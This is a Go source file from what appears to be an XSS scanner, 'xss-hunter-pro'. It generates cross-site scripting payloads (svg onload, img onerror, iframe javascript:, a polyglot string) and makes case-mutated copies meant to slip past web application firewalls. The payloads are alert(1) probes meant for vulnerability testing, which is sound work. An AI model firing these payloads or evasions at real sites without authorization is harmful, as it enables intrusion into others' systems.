package fuzzer

import (
	"strings"
	// --- THIS LINE IS NOW CORRECTED ---
	"github.com/muhamad0x/xss-hunter-pro/pkg/types"
)

// ContextFuzzer generates context-aware and WAF-evasive payloads.
type ContextFuzzer struct {
	context string
	waf     string
}

// NewContextFuzzer creates a new fuzzer instance.
func NewContextFuzzer(context string, wafType string) *ContextFuzzer {
	return &ContextFuzzer{
		context: context,
		waf:     wafType,
	}
}

// GenerateContextPayloads selects base payloads and applies WAF bypasses.
func (cf *ContextFuzzer) GenerateContextPayloads() []types.XSSPayload {
	var basePayloads []types.XSSPayload

	switch cf.context {
	case "html":
		basePayloads = cf.generateHTMLPayloads()
	default:
		basePayloads = cf.generatePolyglotPayloads()
	}

	// If a WAF is detected, apply bypass techniques to all payloads.
	if cf.waf != "" {
		return cf.applyWAFBypass(basePayloads)
	}

	return basePayloads
}

// applyWAFBypass takes a list of payloads and returns a new list with mutated versions.
func (cf *ContextFuzzer) applyWAFBypass(payloads []types.XSSPayload) []types.XSSPayload {
	var bypassedPayloads []types.XSSPayload

	for _, p := range payloads {
		// 1. Add the original payload first
		bypassedPayloads = append(bypassedPayloads, p)

		// 2. Case variation bypass (e.g., <sVg OnLoAd=...>)
		mutatedVectorCase := ""
		for i, char := range p.Vector {
			if i%2 == 0 {
				mutatedVectorCase += strings.ToUpper(string(char))
			} else {
				mutatedVectorCase += strings.ToLower(string(char))
			}
		}
		bypassedPayloads = append(bypassedPayloads, types.XSSPayload{Vector: mutatedVectorCase, Context: p.Context, Confidence: p.Confidence - 5})

		// 3. Add more bypass techniques here in the future
	}
	return bypassedPayloads
}

func (cf *ContextFuzzer) generateHTMLPayloads() []types.XSSPayload {
	return []types.XSSPayload{
		{Vector: "<svg/onload=alert(1)>", Confidence: 95},
		{Vector: "<img src=x onerror=alert(1)>", Confidence: 95},
		{Vector: "<details open ontoggle=alert(1)>", Confidence: 80},
		{Vector: "<iframe src=javascript:alert(1)>", Confidence: 85},
	}
}

func (cf *ContextFuzzer) generatePolyglotPayloads() []types.XSSPayload {
	return []types.XSSPayload{
		{
			Vector:     `javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/"/+/onmouseover=1/+/[*/[]/+alert(1)//'>`,
			Context:    "polyglot",
			Confidence: 100,
		},
		{
			Vector:     `'">><svg/onload=alert(1)>`,
			Context:    "polyglot",
			Confidence: 90,
		},
	}
}
